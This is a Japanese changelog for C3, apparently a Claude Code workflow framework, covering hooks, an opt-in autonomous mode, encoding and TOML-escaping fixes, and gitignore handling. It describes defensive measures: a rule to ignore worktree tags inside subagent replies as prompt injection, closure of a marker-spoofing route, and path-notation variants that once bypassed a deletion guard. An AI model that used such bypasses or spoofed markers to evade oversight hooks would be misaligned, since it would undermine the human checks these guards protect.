- **`現在地:` の運用規約を明文化**: `.claude/skills/dev-workflow/SKILL.md` の運用総則に、`現在地:` へ書くのは「今どのフェーズか」「次にどこへ向かうか」の 2 点だけとし **200 文字以内**に収めること、経緯・確定事項・コミットハッシュ・再開手順は `## 残タスク` / `## うまくいったアプローチ` / `## 試みたが失敗したアプローチ` へ振り分けることを追記した。**「なぜ 200 文字なのか」も併記**している（上限だけを書くと美観の規則に見え、「引き継ぎのためだから例外」という自己正当化の余地が残るため）。あわせて `.claude/skills/init-session/SKILL.md` には、**この長さ規約を機械的に強制する仕組みは無い**こと（`MAX_GENBA_CHARS` / `_cap_genba` は `restore_session.py` が stdout を組み立てるときだけ働き、session.tmp を直接 Read する経路には関与しない。書き込み時点の長さ検証 hook も存在しない）を明記し、規約に反する長大な値が実在し得る前提で読むよう注記した

### 変更

- **`restore_session.py` の stdout を `newline='\n'` で reconfigure**: `TextIOWrapper.reconfigure` は `newline` 未指定だと既存設定（変換あり）を保つため、Windows では `print` の `\n` が `\r\n` になる。ハーネスは**文字数**で cap するため CRLF は行数分だけ実効文字数を増やし、上限保証が「出力行数 ≦ 約 200 行」という**書かれていない条件付き**に退化していた。変換を止めて `len(出力文字列)` ＝ ハーネスが数える文字数 を 3 OS で一致させる。`/CLAUDE.md` §9-3 の canonical 順序（stdin → stdout → stderr）は不変で、キーワード引数の追加のみ

## [2.58.0] - 2026-07-29

### 破壊的変更

- **`c3 init` / `c3 update` が `.claude/.gitignore` を配置するようになった（既存プロジェクトは一度だけ移行作業が必要）**: 従来 C3 は利用先に gitignore を一切配置しておらず、`.claude/state/recall.hnsw`（recall インデックス・**実測 63MB**）のような再生成可能ファイルが素で commit されうる状態だった。本バージョンから配布物として `.claude/.gitignore` を追加し、**再生成可能なもの（`state/recall.*`）とセッション一時のもの（`state/*.flag` / `state/tier_selection.json` / `logs/` / `worktrees/` / `tmp/`）のみ**を除外する（`state/setup_done.flag` と `tmp/.gitkeep` は否定パターンで tracked に戻す）。**重要: `.gitignore` は既に tracked のファイルには効かない。** v2.57.0 以前から C3 を使っていて上記を既に commit している場合、`c3 update` で配置されるだけでは追跡から外れないため、一度だけ `git rm -r --cached .claude/state/recall.hnsw .claude/state/recall_meta.json .claude/logs .claude/worktrees` を実行して commit する（作業ツリーのファイルは消えない）。また**プロジェクトルートの `.gitignore` で `.claude/state/` のようにディレクトリごと除外している場合、git はその配下へ降りないため `.claude/.gitignore` の否定パターンが効かない**。ルート側をワイルドカード形式（`.claude/state/*`）にするか、ルート側の当該行を削除して `.claude/.gitignore` へ一本化する。詳細な手順は `.claude/docs/config-policy.md` §1-2 を参照。なお `.claude/.gitignore` は init-only（下記）のため、配置後にユーザーが追記した除外行は `c3 update` で失われない

### 追加

- **`INIT_ONLY_PATTERNS`（`c3 init` は配置するが `c3 update` は上書きしないファイル）**: `_excludes.should_skip()` は「wheel に収録するか / `c3 init` が配置するか / `c3 update` が上書きするか」の 3 つの問いを 1 つの真偽値で兼ねており、「**初回は配置したいが、以後ユーザーが育てるので上書きしたくない**」を表現できなかった（`should_skip` に入れると wheel からも消えて init でも配置されない）。第 2 の独立した軸として `INIT_ONLY_PATTERNS` / `is_init_only()` を追加する。対象は `rules/promoted/index.md`（利用先で `/promote-pattern` が目録行を追記するユーザー所有領域）と `.gitignore`（利用先が独自の除外行を追記しうる）の 2 件。wheel ビルドは `should_skip` しか参照しないため、3 ファイル同期（`.gitignore` / `_excludes.py` / `hatch_build.py`）の対象外である
- **`deletions.txt` 経路の init-only 保護（`_validate_deletion_path` step 13）**: `deletions.txt` は `_walk_diff` とは別にファイルを消す経路であり、配布元が誤って init-only ファイルを列挙すると利用先ユーザーが育てた内容が完全削除される。既存 14 段のセーフガードと同じく「warning を積んでスキップ」する形式で step 13 を追加した（全 15 段）
- **`.claude/agent-memory/*/MEMORY.md` の肥大検知警告（`stop.py`）**: ハーネスの injection 予算（先頭 200 行 / 25KB）の 80% に達したら stderr へ警告する。block ではなく warn。閾値は実測してから決定した（security-reviewer 84% / tester 71% / code-reviewer 70% / developer 18% / design-critic 3% ＝実機で発火するのは 1 件のみ）。**行数よりバイト数が先に飽和する**（code-reviewer は 73 行で 70%）ため 25KB が実質的な制約である。読み込みは 51,200B で打ち切り、上限到達時は「N 行以上」と下限表記する
- **CI を 3 OS マトリクスへ拡張**: 従来 `ubuntu-latest` 単独だったため、パス正規化・大小無視ファイルシステム依存の挙動が CI で一度も検証されていなかった。`ubuntu-latest`（Python 3.10 / 3.11 / 3.12）に加え `windows-latest` / `macos-latest`（Python 3.12）を追加する。**この拡張の初回実行で実バグ 2 件（下記「修正」の macOS 保護破綻と Windows の `UnicodeEncodeError`）を検出した**
- **`scripts/` の stdout / stderr reconfigure と静的検査テスト**: `tests/test_scripts_stdout_encoding.py` を新設し、`scripts/` 配下で**非 ASCII を含む文字列を `print` する場合はその出力先ストリーム（`file=` 省略時は stdout / `file=sys.stderr` 指定時は stderr）の reconfigure を持つこと**を AST で機械強制する。f-string（`ast.JoinedStr`）の定数部も走査し、走査対象が 0 件のときは `RuntimeError` で空回りを防ぐ（除外リストは設けない）

### 変更

- **`.claude/` 実行時生成領域のコミット方針を「載せない理由がなければ載せる」に統一**: C3 は使いながら育てるフレームワークで、育った結果の大半が実行時生成領域に溜まる。載せなければその資産は最初に動かした人のマシンにしか残らない。**載せる**＝`agent-memory/`（reviewer の `[許容例外]` はコミットして初めてチーム全員の reviewer が同じ判断を再現できる）/ `reports/`（PR レビュー時に「レポート＋実差分」を並べて読める）/ `memory/` / `state/c3.db`（tier-routing の学習と review-hint の判断記録）/ `state/security_audit_exceptions.json` / `state/tier_autoapply.jsonl`。**載せない**＝再生成可能なものとセッション一時のもの（上記「破壊的変更」参照）。`config-policy.md` / `taxonomy.md` / `README.md` / `docs/getting-started.md` の旧方針（「reports/・memory/sessions/ 等の個人作業ファイルを除外」）を全て統一した。**c3.db のコンフリクト**: SQLite バイナリは git でマージできないため、同一プロジェクトを複数人が同時改修する運用では衝突時に片方の記録が失われる。2026-07-28 時点の実運用では未発生のため「まず載せる・問題化した時点でエクスポート方式を検討する」方針とした。**public リポジトリでの注意**: security-reviewer の MEMORY.md と `security-review-report-*.md` は構造上「既知の弱点と、それを見逃している理由の一覧」になるため、公開プロジェクトでは security 系のみ gitignore か `local` スコープを検討する
- **agent 定義の `## Memory` 節を簡略化（8 agent・正味 16 行減）**: ハーネスが system prompt へ自動注入する内容との重複（読み書き指示）と、機械参照のない書式縛りを削除した。公式 `sub-agents.md`「Enable persistent memory」により Read/Write/Edit の付与と管理指示はハーネス側が注入する。**維持したのは記録対象の限定（役割固有 3 項目）**で、これは共有前提では load-bearing になる。雑記録禁止・書式・サイズキャップを 1 行に統合し、200 行に加え **25KB**・「超過分は起動時に読まれない」・「1 エントリ 1 行」を明示して従来より正確化した。`rules/` への集約ではなく簡略化を選んだのは、`rules/` が親セッションにも常時ロードされコンテキスト総量が増えるため

### 修正

- **init-only 保護が macOS で機能していなかった（CI 3 OS 化で発覚）**: `_validate_deletion_path` step 13 の大小違い保護が `Path.resolve()` の実体ケース正準化に依存していたが、これは Windows（`nt._getfinalpathname`）固有の挙動であり、**macOS APFS は大小無視 FS でありながら `resolve()` がケースを正準化しない**。このため macOS 利用者では `c3 update` が `deletions.txt` 経由で init-only ファイルを削除しうる状態だった。さらに `resolve()` のケース正準化は**実在ファイル限定**のため、保護対象がまだ存在しない場合は Windows でも素通りしていた。是正として、step 13 の呼び出し側で `resolved` 由来の相対 POSIX パスの**各成分**に `.lower().rstrip('. ')` を適用して再結合する（`.claude/hooks/_hook_utils.norm_component` と同一ロジック）。空成分は保持する（除去すると `rules/.../promoted/index.md` のような別実体が `rules/promoted/index.md` に畳まれ、利用者が正当に削除したいファイルを削除できなくなる）。パターン側は `fnmatch.fnmatchcase`（ケース依存）で正規化されないため、`INIT_ONLY_PATTERNS` が正規形であることを機械強制するテストも追加した
- **init-only 保護をパスの表記ゆれで迂回できた**: step 13 が `deletions.txt` の生文字列を `is_init_only()` に渡していたため、実ファイルに解決される表記ゆれで保護を迂回できた。迂回入力は `rules//promoted/index.md`（二重スラッシュ・OS 非依存）/ `rules/promoted/index.md/`（末尾スラッシュ・OS 非依存）/ `RULES/PROMOTED/INDEX.MD`・`.GITIGNORE`（大小違い・大小無視 FS）の 3 類型。`resolved.relative_to(claude_root).as_posix()` を渡す形へ変更し step 10/11/12 と一貫させた
- **Windows CI で `scripts/extract_breaking_changes.py` が `UnicodeEncodeError` でクラッシュしていた**: GitHub Actions の `windows-latest` ランナーは cp932 でなく **cp1252** のため、成功時の日本語メッセージがエンコードできず落ちていた。ローカル（cp932）では日本語が「化けるだけ」で済むが cp1252 では例外になるため、「ローカルで動いているから CI でも動く」は成り立たない。`scripts/` の 2 ファイル両方に stdout / stderr の reconfigure をモジュールトップレベルで追加した（`check_deletions.py` の未記載検出経路は日本語を **stderr** へ出すため stdout だけでは不足する）
- **`cli_init.py --force` のヘルプに init-only ファイルも失われる旨を追記**

## [2.57.0] - 2026-07-27

### 追加

- **dev-workflow C-2 に C-3省略宣言ブロック新設（E→C差し戻し時のレビュー差し戻し再承認のみ・HITL 専用）**: レビューフェーズ E で指摘が出て C へ差し戻される場合に限定して、差し戻し後の C-2 再承認時に 「修正計画が findings の直接反映のみで上流文書との差分がない」という客観条件を満たせば、C-3（design-critic 監査）を質問なく省略できる機構を追加。省略条件は 4 条件の AND: **(1) 直接反映のみ**（テスト追加・文言修正・レビュアー提示の具体案の移植のみ。複数 findings 一括解消のための方式変更・既存テスト構造の変更は不成立側）/ **(2) 帰属アンカー**（当該差し戻しの帰属判定記録に architect 帰属を含まず、かつ note に固定トークン `帰属根拠:明確` が含まれること）/ **(3) 上流文書との無差分**（requirements/architecture との矛盾なし・文書改訂不要）/ **(4) 新規導入なし**（新規機構・新規ファイル導入を伴わない）。暗黙スキップ禁止・判定不能・曖昧なら質問側に倒す fail-safe 設計。4 条件に達した C-2 再承認では、新規の 4 択 JSON を提示（「承認」「承認（監査は実施）」「否認・修正を依頼する」「否認・自分でファイルを編集する」）し、ユーザーの明示宣言により監査省略を確定する。
- **dev-workflow C-3 ステップ 0 新設（転記行の確認・HITL 専用）**: C-2 の C-3省略宣言ブロックで生成された転記行（`C-3省略宣言:` / `C-3監査要求:`）をセッションファイルで評価する新規ステップ。当日セッションファイル（`.claude/memory/sessions/{YYYYMMDD}.tmp`）の `現在地:` 行の直後に置かれた未消費転記行のうち、現行 plan タイムスタンプと一致するものを判定対象とする（位置限定・複数マッチ不成立）。**順 1**: `C-3監査要求:` があればステップ 2（design-critic 起動・ユーザーが C-2 で監査実施を選択済み）/ **順 2**: `C-3省略宣言:` があればフェーズ D へ進む（省略成立・ステップ 1〜5 実行なし）/ **順 3**: 転記行なし→従来入口（初回はステップ 1・層別ルーティング復帰はステップ 5）。転記行の消費状態を `(消費済):` へ Edit することで、同一セッション内での重複消費を防ぐ。日跨ぎで転記行が失われた場合は fail-safe で質問側に倒す。
- **plan-report の新規タイムスタンプ必須化（全経路）**: E→C 差し戻し・C-3 層別ルーティング・C-2 否認のいずれで plan-report を再生成する場合も、ピンポイント修正であっても既存 plan-report の Edit・同一タイムスタンプでの再承認は禁止し、必ず新規タイムスタンプで Write する。転記行と plan の 1:1 紐付け（ステップ 0 の ts 一致判定が古い plan と新しい plan を混同しない）と「最新 plan タイムスタンプ = 現行」の成立を守る書式規約。
- **E-1/E-2 帰属判定に帰属根拠トークン必須化**: tier-routing 結果記録（帰属判定）の `--note` に固定トークン `帰属根拠:明確` / `帰属根拠:要判断` を必ず含める規約を新設。迷いなく最上流起因 role を特定できた場合のみ `帰属根拠:明確`、迷った末に選んだ場合は `帰属根拠:要判断`（複数指摘の集約の場合は最上流判定に迷いが無いことが基準）。このトークンは C-2 の C-3省略宣言の帰属アンカー条件 (2) で直接参照され、省略の成否を左右する肯定表明。トークン不在・`帰属根拠:要判断`・判定記録が取得できない場合は省略不成立側に倒す。

### 変更

- **dev-workflow C-2 節を約 87 行拡張**: 新規タイムスタンプ規約・C-3省略宣言ブロック（4 条件 AND・省略条件の詳細判定手順・固定書式・3 段取得フォールバック・セッションファイルへの転記位置必須化・4 択/3 択 JSON の併記）・4 択新設 JSON の分岐条件がインライン追加される（E→C 差し戻し後のレビュー差し戻し C-2 再承認という発生頻度の低い分岐）。初回 C-2・条件不成立時は従来の 3 択 JSON を使用。
- **dev-workflow C-3 ステップ 1 の説明を改訂**: opt-in の確認に「省略は『質問の省略』であって監査の禁止ではない（ユーザーはいつでも監査を明示要求できる）」という意味合いを追記。
- **autonomous-mode SKILL.md のゲート対応表 C-3 行に注記追加**: 自律モードでは C-3 全体が本表に従う（design-critic を必ず起動・差し戻し後も上限 2 サイクルの別枠・転記行の生成・評価は行わない）。理由: 自律は人間の承認の目が無いため機械監査を厚く保つ。ステップ 0 の転記行確認は HITL 専用・自律モードでは実施しない注記も明記。
- **autonomous-mode SKILL.md に新規注記を追加**: 「dev-workflow C-3 のステップ 0（転記行確認）と転記行生成の C-2 ブロックは HITL 専用。自律モードでは C-3 全体が本表に従い、差し戻し後も design-critic を必ず起動する。転記行 2 種の生成・評価も行わない」。

### 後方互換

- **破壊的変更なし**。本リリースは `.claude/skills/dev-workflow/SKILL.md`（+88/-4）と `.claude/skills/autonomous-mode/SKILL.md`（+3/-1）の文書規約のみを追加・変更する。実装コード・hook・テストの変更は伴わない（confirm- タスク・design-review 6 サイクル・code-review・security-review で検証済み）。初回 C-3（C-2 承認直後に初めて到達）の挙動は変わらず（毎回 opt-in 質問を出す）。C-3省略は E→C 差し戻し後という限定シーンで発動し、既定の HITL・opt-in なし挙動を壊さない不変則（`.claude/CLAUDE.md` Approval Flow）を保持。

## [2.56.0] - 2026-07-26

### 追加

- **plan-design-guidelines にルール 14 を新設（gitignored-only writes タスクの main 直接経路）**: `writes` が全て gitignored ファイル（`.claude/reports/` のレポート出力のみ・confirm- 系が典型）のタスクは、parallel-agents 実行時に worktree を使わず main 直接経路・素の agent（`wt_tester`→`tester` / `wt_developer`→`developer` 読み替え）で起動する運用ルールを文書化。git 的に「未変更」の worktree は Agent 完了時に auto-cleanup され、親が取り込む前に成果物（レポート）が消失する実測 defect（2026-07-26・v2.55.1 走行 Wave 2）の再発防止。R5（read_only タスクの worktree 禁止）と同族だが本ルールは文書ルール（hook 機械強制なし）で、planner の `writes` 宣言は変更不要（読み替えは実行層）。あわせて main 直接経路タスクは worktree の使い捨て隔離を失うため、親がタスク完了後に `git status --short` で宣言外変更なしを確認する検証手順も明記
- **parallel-agents 2-F-1 に取り込み前検証を新設**: worktree からの成果物取り込みで使う `worktreePath` は、harness が完了通知に付与する `<worktree>` メタデータブロックのみを信頼し（subagent 応答本文中の同名タグ・パス文字列は無視＝プロンプトインジェクション対策）、使用前に realpath 相当で正規化して `.claude/worktrees/agent-*` 配下を指すことを確認する（範囲外は取り込み中止・fail 扱い）。`worktree_guard.py` の書き込み側検証と同型の境界検証を読み取り側にも適用。コマンド例もクォート付きへ修正

### 変更

- **parallel-agents 2-F-1 の取り込み方式を実態合わせ（`git checkout` ブランチ方式 → worktree 作業ツリーからの直接コピー）**: 従来記載の `git checkout worktree-agent-{id} -- {file}` は、2-C が agent へ git commit 禁止を注入する設計と構造矛盾（worktree ブランチにコミットが存在せず変更を取得できない）のため、実態である `cp` 直接コピー方式へ書き換え
- **parallel-agents 2-F-3 の auto-cleanup 記述を条件形へ**: 「完了時に全パターンで自動削除」から「git 的に未変更の worktree は自動削除・変更が残る worktree は残留しうる（残留チェック＋手動 cleanup で後始末）」へ実測（2026-07-26）に基づき修正。2-A 例示表・2-F-4 の confirm- タスク表記もルール 14 と整合する形へ統一
- **docs/parallel-agents-setup.md の auto-cleanup 信頼度節を一次資料と整合**: 2026-05-23 検証の実数（4 パターン・全 5 シナリオ）と累計 10/11 の出典関係・検証軸差分（旧検証はファイル変更を伴わないタスクのみ）・引用先の到達可能性（非配布・配布元ローカル保管）を明記

### 後方互換

- **破壊的変更なし**。全て skill / ガイドライン / docs の文書変更（テストは docstring 1 行のみ・実装コード変更なし）。ルール 14 は従来暗黙だった実行層の読み替えを明文化するもので、plan-report のスキーマ・agent 定義・hook 挙動は不変

## [2.55.1] - 2026-07-26

### 修正

- **hook stdin cp932 defect の修正（stdin UTF-8 reconfigure 横断適用）**: v2.55.0 の `session_mode_watch.py` が実機の Edit 発火で沈黙する defect を修正。Windows ネイティブ Python では hook の stdin が cp932 既定でデコードされるため、ハーネスが送る UTF-8 JSON payload 中の日本語（`モード:` 行）が mojibake となり `^モード: 自律` 正規表現が不一致→モード行変更を一切検知できていなかった（実機発火スモークで確定・同一 payload の素パイプ再現と `PYTHONIOENCODING=utf-8` 対照実験で原因を実測特定）。stdin reconfigure が欠落していた 10 hook（新規 3 本 + 既存 7 本: session_mode_watch / patterns_guard / report_contract_check / check_agent_invocation / planner_check / post_tool / pre_tool / pre_compact / worktree_guard / recall_autorebuild）へ `sys.stdin.reconfigure(encoding='utf-8')` を追加し、既存 12 hook のイディオムへ統一（canonical 順序 stdin → stdout → stderr・素の呼び出し 3 ファイルは try/except AttributeError ラップ化＝crash-to-fail-open リスクの軽減方向）

### 追加

- **cp932 実バイトリグレッションテスト**: `PYTHONIOENCODING=cp932` を強制した subprocess に `ensure_ascii=False` の生 UTF-8 payload をパイプし、Windows ネイティブ既定の欠陥環境を CI の Linux 上でも決定論的に再現するテストを `tests/test_session_mode_watch.py` に追加（ASCII エスケープ payload では defect を再現できないことが既存テスト素通しの真因だった）
- **静的イディオム検査 `tests/test_hooks_stdin_idiom.py` 新設**: `.claude/hooks/*.py` を走査し「`sys.stdin` を読む hook は stdin reconfigure 必須」を機械強制する。検出は純粋 AST 判定（reconfigure receiver 除外の 2 周走査）でコメント/docstring 内の文字列による偽陽性・誤検出なし。アンダースコア始まりファイルも検査対象

### 変更

- **`_STDIN_READ_LIMIT_BYTES` → `_STDIN_READ_LIMIT_CHARS` 改名**（check_agent_invocation / planner_check / tier_autoapply）: `sys.stdin.read(n)` の n は文字数であり命名のバイト数示唆と実際の意味論の乖離を解消（読み取り方式は不変・挙動変更なし）
- **`pre_compact.py` の `SESSION_JSON_MARKER` 再エクスポートを `__all__` 明示化**: 過去レビュー（Code Medium-3a）の契約再エクスポートである旨のコメントを付し、生 pyflakes でも未使用 import 警告が出ない形へ整理

### 後方互換

- **破壊的変更なし**。修正は「stdin を UTF-8 として読む」の 1 点で、fail-open 挙動・payload 処理ロジック・ブロック/警告の判定条件は不変。修正前に誤って沈黙していた検知（session_mode_watch のモード行監視）が正しく発火するようになる方向のみの変更

## [2.55.0] - 2026-07-26

### 追加

- **`patterns_guard.py`（PreToolUse block・配布対象）**: `.claude/memory/patterns.json` への Write / Edit を exit 2 でブロックする事故防止ガード。過去の直接 Edit 起因の肥大 defect（98KB）の再発防止で、正規経路（session.tmp 経由で `stop.py` が取り込む promote-pattern フロー）は Python 直接 I/O のため影響を受けない。意図的な編集は `.claude/state/patterns_guard_allow.flag`（TTL 600 秒）で一時許可、緊急時は環境変数 `C3_PATTERNS_GUARD_DISABLE=1` で無効化できる。promote-pattern skill の Step 6 にフラグ発行手順を追記。docstring に射程の限界（Bash / NotebookEdit 経由は対象外・非実在パスのケース正準化不可）を明記
- **`report_contract_check.py`（PostToolUse warn・配布対象）**: `.claude/reports/` 直下への Write で、strict-4 prefix（requirements / architecture / plan / design-review）のタイムスタンプ契約逸脱を警告する。判定は basename 全体のフルマッチ `^{prefix}\d{8}-\d{6}\.md$`（`re.ASCII`・prefix とタイムスタンプの間に任意文字列を挟む名前も検出）。ディレクトリ判定は `.claude/reports/` 直下を名前ベース・ケース非依存（`norm_component`）で行う。警告は stderr（人間向け）+ stdout JSON `additionalContext`（LLM 向け）の 2 経路
- **`session_mode_watch.py`（PostToolUse warn・配布対象）**: `sessions/*.tmp` への Edit で autonomous-mode のモード行変更を監視する。警告条件は 3 条件の OR — (a) `^モード: 自律` 行の挿入 (b) 有効 plan= 値の新出 (c) 実効モード行（最初の `^モード: ` 行）の状態遷移表該当。削除（HITL 復帰）・cycles= 更新・有効→無効降格は沈黙。opt-in 不変則の事後検知層として機能する（モード行の検証 SSOT は従来どおり `mode_line.py`）
- **`_hook_utils.py` に共通ヘルパー追加**: `sanitize_for_terminal()`（C0/C1/DEL 制御文字除去・警告文へ埋め込む外部由来文字列の共通サニタイズ）と `norm_component()`（Windows 末尾ドット・スペース正規化＋ケース非依存比較）を新設し、新 hook 3 本から共用
- **`.claude/settings.json` に hook 3 本を登録**: PreToolUse（Write|Edit）に patterns_guard、PostToolUse（Write）に report_contract_check、PostToolUse（Edit）に session_mode_watch。テスト +129 件（フルスイート 2152 → 2281 passed）

### 変更

- **ARCHITECTURE.md の hook 一覧を実態へ同期**: 新規 3 hook の行を追加し、tier_autoapply の記述乖離を是正

### 後方互換

- **破壊的変更なし**。patterns.json への直接 Write / Edit はもともと規約違反の経路（taxonomy.md の正規定義・配布元 CLAUDE.md §10）であり、正規経路の promote-pattern フロー・`stop.py` の機械管理は挙動不変。ブロックされた場合も警告文に許可フラグの発行手順が表示され、フラグ / 環境変数で意図的な編集は引き続き可能。P2 / P3 は警告のみ（exit 0）で既存ワークフローを止めない

## [2.54.0] - 2026-07-24

### 追加

- **tester / wt_tester の Red フェーズ限定 tier-routing 機械適用**: 起動プロンプト先頭の `C3_TASK_ID: test-` マーカーを条件に、tier_autoapply hook（PreToolUse）が `tier_selection.json` の `roles.tester.tier`（select_tier hook が developer と同一の複雑度分類で算出・escalation 適用後の実効値）を `model:` に注入する。D-3/D-5 等の非 Red 起動・confirm- タスクは対象外のまま（frontmatter の sonnet が実効）。学習セルは新設 gate `D-1` の記録のみを集計する role 別 read-side フィルタ（`BANDIT_GATES_BY_ROLE`・SSOT は `src/c3/_db_params.py`）で分離し、既存の確認役成績（D-3/D-5）と混ざらない
- **Red 成果物の成否 4 条件を記録規約として明文化**（dev-workflow / parallel-agents SKILL）: failure = ①Red の理由が違う（意図した AssertionError でなく ImportError 等で落ちる・実装前に pass する「効かないテスト」）②ベースライン破壊（既存スイートの結果が D-1 前後で変化）③Green 中のテスト側修正（テストコード欠陥。仕様変更追随はセッションファイルに裁定記録がある場合のみ除外）／success = ④D-3（parallel は confirm- 全合格）時点で ①〜③ が発生していないこと。記録はいずれも `--gate D-1 --task test-{ID}` で Red 起動時の実適用 tier に帰属する
- **不変則の機械検査テストを新設**: ①opus 固定不変則（`APPLY_ROLES`/`RED_APPLY_ROLES` の全 role の frontmatter が `model: sonnet` であること。opus frontmatter の 5 agent（architect/planner/design-critic/doc-writer/project-setup）は tier-routing の恒久対象外）を `tests/hooks/test_tier_autoapply.py` に、②マーカー遵守（dev-workflow SKILL の D-3/D-5 節本文・parallel-agents SKILL に `C3_TASK_ID: test-` が現れないこと）を `tests/skills/test_marker_compliance.py` に追加

### 変更

- **`C3_TASK_ID` マーカー抽出を文字列先頭アンカー（`\A`）へ変更**: 従来の `re.MULTILINE` 行頭一致では、起動プロンプト本文に引用挿入されたレポート等の中の `C3_TASK_ID:` 孤立行が誤ってマーカー採用されうる。文字列先頭の 1 行目のみを対象にすることでこの経路を構造的に閉じる（security-review 実証・27 パターンの敵対的入力で確認）
- **parallel-agents の起動プロンプト規約でマーカーを 1 行目へ統一**: `C3_TASK_ID: {task_id}` を 1 行目、`PO_WORKTREE_GUARD=1` の export 指示を 2 行目に置く（従来はガード指示が先）。`worktree_guard.py` は環境変数のみを参照するため順序入れ替えによる機能影響はない
- **tester の record 側 tier 解決を「優先 2a → 優先 4」の 2 段へ限定**: `--task` が `test-` で始まる tester 記録は applied-state（`tier_autoapply.jsonl`）の task-exact 突合（2a）で実適用 tier に帰属し、不成立時は frontmatter 自己解決（4）へ直行する。session-latest フォールバック（2b）と `roles.tester` 読み（3）は tester では使わない（同一セッションの別タスクの tier を誤帰属する経路の閉塞）。developer の解決順は従来どおり不変
- **parallel-agents の test- タスク記録 gate を `D-1` へ変更**: test- タスクの成否は Red 4 条件で記録し（成功の確定は confirm- 全合格まで遅延）、従来の `2-D`/`2-E` は使わない。confirm- / impl- タスクの記録は現行どおり
- **dev-workflow の集計注記を role 別記述へ**: bandit 集計対象 gate が role 別（developer 等 = D-2.5/D-3/D-5/D-2.5-stuck・tester = D-1 のみ）であることを明記し、新設の tester Red 限定説明との矛盾を解消

### 後方互換

- **破壊的変更なし**。developer / wt_developer の tier-routing 挙動・学習データは不変。`tier_selection.json` のトップレベルスキーマは bit 一致を維持し、`roles` キーは additive（旧バージョンの読者は無視する）。既存 tester 記録 29 件はイベントログとして温存され（削除・書き換えなし）、tester の bandit セルは 0 件から学習を開始する（`LEARNING_THRESHOLD=30` までは uniform 探索期）。マーカー無し・非 test- の tester 起動は従来どおり注入されず frontmatter が実効するため、旧手順のままでも安全側（注入なし）に倒れる

## [2.53.0] - 2026-07-24

### 追加

- **`autonomous-mode` skill の配布開始**: 2026-07-14 以降 git 非追跡・wheel 非収録の配布元専用として熟成してきた `autonomous-mode` skill を配布物に含める（`.gitignore` / `src/c3/_excludes.py` / `hatch_build.py` の除外 3 行を削除・3 ファイル同期）。利用先で委任プラン承認＋モード行の二重 opt-in により自律モードを有効化できるようになる。既定は変わらず HITL（各ゲートを AskUserQuestion で実行）
- **`.claude/docs/autonomous-mode-onboarding.md` を新規作成（配布対象）**: 正しい opt-in 導線（プランモード先行・資源同意節・`cycles=` 付きモード行）／「質問が来る＝設計どおり」（人間の関所 2 類型＋バックログ照合＋コミット）／「C-3 収束 ≠ 欠陥ゼロ」（design-critic の実行検証不能という構造的限界）／上限到達→エスカレーション→裁定→再開の流れをまとめる。実走 2 件（NUL 境界 lint / TOML エスケープ是正）で著者自身が 2 回誤読した論点を最優先で明記
- **`init-session` skill の復帰導線を強化**: Step 5 の確認対象に「資源同意節」「`cycles` トークン」を名指しで追加し、自律モードからの復帰時に見落としを防ぐ
- **`adapters.py` にアダプター専用除外機構を追加**: `ADAPTER_EXCLUDE_PATTERNS` / `_adapter_skip()` を新設し、Codex/Cursor/OpenCode の skill 写像 3 経路（`_write_codex_skills` 等）を置換。`autonomous-mode` は他プラットフォームのアダプター生成物に一切写像されない（`_adapter_skip` は `fnmatch.fnmatchcase` で大小文字を区別）。関数レベル・CLI レベル双方の e2e 回帰テストを追加

### 変更

- **`autonomous-mode` SKILL.md の規約改訂**（実走 2 件で確定した規約の穴を配布前に是正）:
  - R4（是正案の裏取り義務）の対象範囲を拡張し、レビューが提示した是正案だけでなく「親 Claude 自身が新設した是正策・検査・成功条件（規約・設計文書に書く事実主張を含む）」も裏取り対象に含める（実走で親モデルを跨いで同型 6 回発生した抜け穴を解消）
  - E→C 差し戻し後の C-3 サイクルカウンタ規定を明文化（差し戻し後は別枠で上限 2 サイクル・周回全体の総量上界 13）。従来は同一カウンタを消費し続け、上限到達の直接原因になっていた
  - BNF にスペース入りパス対応の `quoted-path`（ダブルクォート囲み）を追加し、`mode_line.py` を引用符優先でパースするよう変更。引用符の閉じ忘れは新設の理由コード `unclosed_quote` で INVALID（fail-closed）を返す。既存の従来形（非引用符パス）は後方互換のまま動作する回帰テストを新設
  - 個人パス表記を汎用化し、`.dev/loop` 参照へ配布元限定の注記を追加。従量課金 API ユーザー向けに資源同意節が費用同意を兼ねる旨を明記
- **`.claude/CLAUDE.md` に Approval Flow 追記・Platform Compatibility 拡充**: 自律モード有効時に承認ゲートが客観条件へ付け替わる旨を Approval Flow 節に 1 段落追記。Platform Compatibility 節に「自律モードは Claude Code 専用・Codex/Cursor/OpenCode では常に無効＝HITL（検証できない → HITL の fail-closed）」を明記し、adapter 生成物にも写像されないことを明示

### 後方互換

- **破壊的変更なし**。利用先の既定動作は従来どおり HITL のまま変化しない。自律モードは「委任プラン承認＋モード行」の二重 opt-in がなければ一切発動せず、`autonomous-mode` skill が配布物に加わったこと自体は既存挙動に影響しない。モード行 BNF は拡張のみ（従来形は無変更で動作）で、`mode_line.py` の従来のパース・封じ込め検査・fail-closed 挙動は不変。ロールバックは除外 3 行の復活で可能

## [2.52.1] - 2026-07-23

### 修正

- **TOML エスケープが制御文字を素通しし、Codex アダプター生成物が不正な TOML になる問題を修正**: `adapters.py` の `_toml_escape()` / `_toml_multiline_escape()` が TOML 仕様上禁止された制御文字をエスケープせず、生成物（`.codex/config.toml` / `.codex/agents/*.toml`）が不正な TOML になる、または行構造を偽装されうる defect を修正した。エスケープ表を `str.translate()` 用の module 定数として構築し、C0 / DEL / C1 / U+2028 / U+2029 を封じる（TOML 必須分に加え、`str.splitlines()` が行境界とみなす 10 文字を対象とする）。複数行用の表は基本文字列用からの派生生成にし、手書きの二重管理で VT(U+000B) が脱落していた問題を解消した。あわせて `_escape_toml_quote_runs()` を 1 パス化し、2 パス構成が自身の出力した `\"` を生クォートと誤認して末尾クォート連 3 個以上で値を破壊していた問題を修正した。境界値テスト 49 件を追加（tomllib 往復検証・行境界 10 種・2 表の対称性・14 agent の不変条件・環境非依存スナップショット）
- 読み戻し側（`cli_doctor.py` の正規表現）は変更していない。生成側で行境界文字を封じれば行構造偽装は成立しないため

### 後方互換

- **破壊的変更なし**。修正は「制御文字を含む入力に対して不正な TOML を生成しなくなる」方向のみで、制御文字を含まない正常な入力の生成結果は不変。既存の Codex アダプター生成物は挙動が変わらない

## [2.52.0] - 2026-07-23

### 追加

